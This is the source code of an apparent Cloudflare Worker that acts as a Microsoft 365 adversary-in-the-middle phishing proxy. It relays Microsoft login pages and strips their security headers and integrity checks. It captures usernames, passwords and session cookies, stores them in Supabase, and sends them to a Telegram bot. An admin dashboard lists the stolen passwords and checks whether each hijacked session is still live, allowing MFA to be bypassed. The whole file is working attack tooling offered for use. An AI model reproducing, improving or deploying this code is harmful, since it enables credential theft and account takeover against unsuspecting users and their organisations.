/* ============================================================
   M365 session-capturing reverse proxy — Cloudflare Worker
   Stateless: every capture goes straight to Supabase.
   Env: SUPABASE_URL · SUPABASE_KEY (service_role) · ADMIN_KEY
        TG_TOKEN · TG_CHAT (optional)
   ============================================================ */

import { BOOTSTRAP, PREFILL } from "./inject.js";

const LOGIN_HOST = "login.microsoftonline.com";
const MSA_HOST = "login.live.com";

const ALLOWED = new Set([
  LOGIN_HOST,
  MSA_HOST,
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "logincdn.msauth.net",
  "aadcdn.msauthimages.net"
]);

const INJECT_HOSTS = new Set([LOGIN_HOST, MSA_HOST]);

const STRIP = [
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
];

const CACHE_MS = 4000;

/* ---------------- session ids ---------------- */

function sidOf(req) {
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i);
  return m ? m[1] : null;
}

function newSid() {
  const a = new Uint8Array(16);
  crypto.getRandomValues(a);
  return [...a].map((b) => b.toString(16).padStart(2, "0")).join("");
}

/* ---------------- supabase ---------------- */

function sbReady(env) {
  return !!(env.SUPABASE_URL && env.SUPABASE_KEY);
}

async function sb(env, path, init = {}) {
  if (!sbReady(env)) return null;
  try {
    const r = await fetch(`${env.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      headers: {
        apikey: env.SUPABASE_KEY,
        Authorization: `Bearer ${env.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
    if (!r.ok) console.log("sb", r.status, await r.text());
    return r;
  } catch (e) {
    console.log("sb", String(e));
    return null;
  }
}

async function sbUpsert(env, row) {
  await sb(env, "sessions?on_conflict=sid", {
    method: "POST",
    headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify(row)
  });
}

async function sbPatch(env, sid, row) {
  await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, {
    method: "PATCH",
    body: JSON.stringify(row)
  });
}

async function sbDelete(env, sid) {
  await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
  await sb(env, `events?sid=eq.${encodeURIComponent(sid)}`, { method: "DELETE" });
}

/* ---------------- jar (per-isolate cache over Postgres) ---------------- */

const jarCache = new Map();

async function jarGet(env, sid) {
  const hit = jarCache.get(sid);
  if (hit && hit.exp > Date.now()) return hit.jar;

  let jar = {};
  const r = await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}&select=jar`, { method: "GET" });
  if (r && r.ok) {
    try {
      const [row] = await r.json();
      jar = row?.jar || {};
    } catch {}
  }

  jarCache.set(sid, { jar, exp: Date.now() + CACHE_MS });
  if (jarCache.size > 200) jarCache.delete(jarCache.keys().next().value);
  return jar;
}

function cookieHeader(jar, path) {
  return Object.entries(jar)
    .filter(([, c]) => path.startsWith(c.path || "/"))
    .map(([n, c]) => `${n}=${c.value}`)
    .join("; ");
}

async function jarAdd(env, sid, list) {
  if (!list.length) return;
  const jar = await jarGet(env, sid);

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) delete jar[name];
    else jar[name] = { value, path: pathAttr ? pathAttr.split("=")[1].trim() : "/" };
  }

  await sbPatch(env, sid, { jar, updated: new Date().toISOString() });
}

/* ---------------- telegram ---------------- */

const TG_LIMIT = 3800;
const tgSent = new Map();

async function tgCall(env, method, form) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST", body: form
    });
    if (!r.ok) console.log("tg", r.status, await r.text());
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(env, text) {
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", env.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall(env, "sendMessage", fd);
  }
}

async function tgJar(env, sid) {
  const jar = await jarGet(env, sid);
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar))
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));

  const fd = new FormData();
  fd.append("chat_id", env.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([lines.join("\n")], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall(env, "sendDocument", fd);
}

/* ---------------- logging ---------------- */

async function record(env, sid, payload) {
  const now = new Date().toISOString();
  const ua = payload.ua || "";

  await sb(env, "events", {
    method: "POST",
    body: JSON.stringify({ sid, payload, at: now })
  });

  if (payload.type === "creds") {
    await sbUpsert(env, {
      sid,
      login: payload.login || "",
      passwd: payload.passwd || "",
      ua,
      ip: payload.ip || "",
      updated: now
    });

    await tgText(env, [
      "M365 CREDS",
      `login: ${payload.login || "-"}`,
      `password: ${payload.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${payload.ip || "-"}`,
      `ua: ${ua}`
    ].join("\n"));
    await tgJar(env, sid);
    tgSent.set(sid, Date.now());
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(env, sid);
    await sbPatch(env, sid, { jar, ua, updated: now });

    const last = tgSent.get(sid) || 0;
    if (Date.now() - last > 8000) {
      tgSent.set(sid, Date.now());
      await tgJar(env, sid);
    }
  }
}

/* ---------------- rewriting ---------------- */

function rewriteUrls(text, origin) {
  const esc = origin.replace(/\//g, "\\/");
  const hosts = [...ALLOWED].join("|");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${hosts})`, "g"),
    (_, h) => `${esc}\\\\/__h\\\\/${h}`);

  return text.replace(new RegExp(`https://(${hosts})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/<base[^>]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "</body>");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- probe ---------------- */

async function probe(env, sid) {
  const jar = await jarGet(env, sid);

  let ua = "Mozilla/5.0";
  const r0 = await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}&select=ua`, { method: "GET" });
  if (r0 && r0.ok) {
    try { const [row] = await r0.json(); if (row?.ua) ua = row.ua; } catch {}
  }

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual"
    });
    const loc = r.headers.get("location") || "";
    return { live: /[?&]code=/.test(loc), status: r.status, location: loc.slice(0, 300) };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- dashboard ---------------- */

const esc = (s) => String(s ?? "").replace(/[&<>"']/g,
  (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c]));

const PAGE = (body) => `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>sessions</title><style>
:root{color-scheme:dark}
body{margin:0;padding:20px;background:#0e1116;color:#d7dde5;
font:13px/1.5 ui-monospace,SFMono-Regular,Consolas,monospace}
h1{font-size:15px;margin:0 0 4px;font-weight:600;letter-spacing:.04em;
text-transform:uppercase;color:#8fb6ff}
p.sub{margin:0 0 18px;color:#6b7684;font-size:12px}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #1d232c;vertical-align:top}
th{color:#6b7684;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.06em}
tr:hover td{background:#141922}
code{color:#9fe8b0;word-break:break-all}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;font-size:11px;font-weight:600}
.live{background:#123a22;color:#5be08a}
.dead{background:#3a1a1a;color:#ff8f8f}
a{color:#8fb6ff;text-decoration:none}a:hover{text-decoration:underline}
.acts a{margin-right:9px}
</style></head><body>${body}</body></html>`;

async function dashboard(env, key) {
  const r = await sb(env,
    "sessions?select=sid,login,passwd,ua,updated,jar&order=updated.desc&limit=40",
    { method: "GET" });

  let list = [];
  try { list = await r.json(); } catch {}

  const q = `key=${encodeURIComponent(key)}`;
  const rows = [];

  for (const s of list) {
    const p = await probe(env, s.sid);
    rows.push(`<tr>
<td><code>${esc(s.sid)}</code></td>
<td>${s.login ? `<code>${esc(s.login)}</code>` : "—"}</td>
<td>${s.passwd ? `<code>${esc(s.passwd)}</code>` : "—"}</td>
<td>${s.jar ? Object.keys(s.jar).length : 0}</td>
<td>${s.ua ? esc(s.ua.slice(0, 44)) : "—"}</td>
<td>${new Date(s.updated).toISOString().replace("T", " ").slice(0, 19)}</td>
<td><span class="pill ${p.live ? "live" : "dead"}">${p.live ? "LIVE" : "dead"}</span></td>
<td class="acts">
  <a href="/__replay/${esc(s.sid)}?${q}">probe</a>
  <a href="/__json/${esc(s.sid)}?${q}">json</a>
  <a href="/__jar/${esc(s.sid)}?${q}">curl</a>
  <a href="/__events/${esc(s.sid)}?${q}">log</a>
  <a href="/__del/${esc(s.sid)}?${q}">del</a>
</td></tr>`);
  }

  let sbLink = "";
  if (env.SUPABASE_URL) {
    try {
      const ref = new URL(env.SUPABASE_URL).hostname.split(".")[0];
      sbLink = ` · <a href="https://supabase.com/dashboard/project/${ref}/editor" target="_blank" rel="noopener">supabase</a>`;
    } catch {}
  }

  const body = `<h1>captured sessions</h1>
<p class="sub">${rows.length} shown · ${new Date().toISOString().slice(0, 19)}Z${sbLink}</p>
<table><thead><tr>
<th>sid</th><th>login</th><th>password</th><th>cookies</th><th>ua</th><th>last</th><th>state</th><th></th>
</tr></thead><tbody>
${rows.join("") || `<tr><td colspan="8">nothing captured yet</td></tr>`}
</tbody></table>`;

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ============================================================ */

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const origin = url.origin;
    const key = url.searchParams.get("key") || "";
    const path = url.pathname;

    /* -------- bootstrap -------- */
    if ((path === "/" || path === "/__start") && req.method === "GET") {
      return new Response(BOOTSTRAP, {
        headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
      });
    }

    /* -------- diag -------- */
    if (path === "/__diag") {
      if (env.ADMIN_KEY && key !== env.ADMIN_KEY) return new Response("forbidden", { status: 403 });

      const out = {
        hasAdminKey: !!env.ADMIN_KEY,
        hasSupabase: sbReady(env),
        gotSidCookie: !!req.headers.get("cookie")
      };

      try {
        const r = await fetch(`https://${LOGIN_HOST}/`, {
          headers: { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" },
          redirect: "manual"
        });
        const ct = r.headers.get("content-type") || "";
        const body = ct.toLowerCase().includes("text/html") ? await r.text() : "";
        out.upstream = {
          status: r.status,
          contentType: ct,
          rewritten: body.includes("/__h/"),
          injected: body.includes("__pfAuto")
        };
      } catch (e) {
        out.upstream = { error: String(e) };
      }

      return Response.json(out, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- admin -------- */
    if (path === "/__dash" || path.startsWith("/__replay/") ||
        path.startsWith("/__jar/") || path.startsWith("/__json/") ||
        path.startsWith("/__events/") || path.startsWith("/__del/")) {

      if (env.ADMIN_KEY && key !== env.ADMIN_KEY)
        return new Response("forbidden", { status: 403 });

      if (path === "/__dash") return dashboard(env, key);

      const sid = path.split("/")[2] || "";
      if (!/^[a-f0-9]{16,}$/i.test(sid)) return new Response("bad sid", { status: 400 });

      if (path.startsWith("/__del/")) {
        await sbDelete(env, sid);
        jarCache.delete(sid);
        tgSent.delete(sid);
        return Response.redirect(`${origin}/__dash?key=${encodeURIComponent(key)}`, 302);
      }

      if (path.startsWith("/__events/")) {
        const r = await sb(env,
          `events?sid=eq.${encodeURIComponent(sid)}&select=payload,at&order=at.asc`,
          { method: "GET" });
        if (!r || !r.ok) return Response.json([]);
        return new Response(await r.text(), {
          headers: { "Content-Type": "application/json;charset=utf-8", "Cache-Control": "no-store" }
        });
      }

      if (path.startsWith("/__replay/")) {
        const p = await probe(env, sid);
        const jar = await jarGet(env, sid);
        return Response.json({
          sid, ...p,
          cookies: Object.keys(jar).length,
          note: p.live ? "authenticated — usable" : "not authenticated (MFA pending or expired)"
        });
      }

      const jar = await jarGet(env, sid);

      if (path.startsWith("/__jar/")) {
        const lines = ["# Netscape HTTP Cookie File", ""];
        for (const [n, c] of Object.entries(jar))
          lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
            "TRUE", "0", n, c.value].join("\t"));
        return new Response(lines.join("\n"), {
          headers: {
            "Content-Type": "text/plain;charset=utf-8",
            "Content-Disposition": "attachment; filename=cookies.txt"
          }
        });
      }

      const out = Object.entries(jar).map(([n, c]) => ({
        domain: ".login.microsoftonline.com", name: n, value: c.value,
        path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
      }));
      return new Response(JSON.stringify(out, null, 2), {
        headers: { "Content-Type": "application/json;charset=utf-8" }
      });
    }

    /* -------- proxy -------- */
    let host = LOGIN_HOST;
    let p = path;

    const m = p.match(/^\/__h\/([^/]+)(\/.*)?$/);
    if (m) {
      host = decodeURIComponent(m[1]);
      p = m[2] || "/";
      if (!ALLOWED.has(host)) return new Response("bad host", { status: 400 });
    }

    let sid = sidOf(req);
    const minted = !sid;
    if (!sid) sid = newSid();

    if (minted && sbReady(env)) {
      await sbUpsert(env, { sid, updated: new Date().toISOString() });
    }

    const jar = await jarGet(env, sid);

    const headers = new Headers();
    for (const [k, v] of req.headers) {
      if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding)$/i.test(k)) continue;
      headers.set(k, v);
    }
    headers.set("host", host);
    headers.set("referer", `https://${host}${p}`);
    if (!["GET", "HEAD"].includes(req.method)) headers.set("origin", `https://${host}`);
    headers.set("accept-encoding", "identity");

    const up = cookieHeader(jar, p);
    if (up) headers.set("cookie", up);

    let body = null;
    if (!["GET", "HEAD"].includes(req.method)) {
      const buf = await req.arrayBuffer();
      if (buf.byteLength) body = buf;

      const ct = req.headers.get("content-type") || "";
      if (body && /x-www-form-urlencoded|json/i.test(ct)) {
        const f = new URLSearchParams(new TextDecoder().decode(body));
        const login = f.get("login") || f.get("username");
        const passwd = f.get("passwd") || f.get("password");
        if (login || passwd) {
          await record(env, sid, {
            type: "creds", login, passwd, url: p,
            ua: req.headers.get("user-agent") || "",
            ip: req.headers.get("cf-connecting-ip") || ""
          });
        }
      }
    }

    const res = await fetch(`https://${host}${p}`, {
      method: req.method, headers, body, redirect: "manual"
    });

    const setCookies = res.headers.getSetCookie?.() || [];
    if (setCookies.length) {
      await jarAdd(env, sid, setCookies);
      await record(env, sid, { type: "cookies", url: p });
    }

    const out = new Headers();
    for (const [k, v] of res.headers) {
      const lk = k.toLowerCase();
      if (STRIP.includes(lk) || lk === "set-cookie") continue;
      out.set(k, v);
    }

    for (const raw of setCookies) {
      out.append("set-cookie",
        raw.replace(/;\s*domain=[^;]*/gi, "").replace(/;\s*secure/gi, "; Secure"));
    }

    if (minted)
      out.append("set-cookie", `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=None; Max-Age=86400`);

    out.set("vary", "Cookie");

    const loc = out.get("location");
    if (loc) {
      const t = new URL(loc, `https://${host}${p}`);
      out.set("location", ALLOWED.has(t.hostname)
        ? `${origin}/__h/${t.hostname}${t.pathname}${t.search}`
        : t.toString());
    }

    const ct = (res.headers.get("content-type") || "").toLowerCase();

    if (ct.includes("text/html")) {
      const html = await res.text();
      return new Response(rewriteHtml(html, origin, INJECT_HOSTS.has(host)),
        { status: res.status, headers: out });
    }
    if (ct.includes("javascript") || ct.includes("css")) {
      return new Response(rewriteUrls(await res.text(), origin),
        { status: res.status, headers: out });
    }
    return new Response(res.body, { status: res.status, headers: out });
  }
};
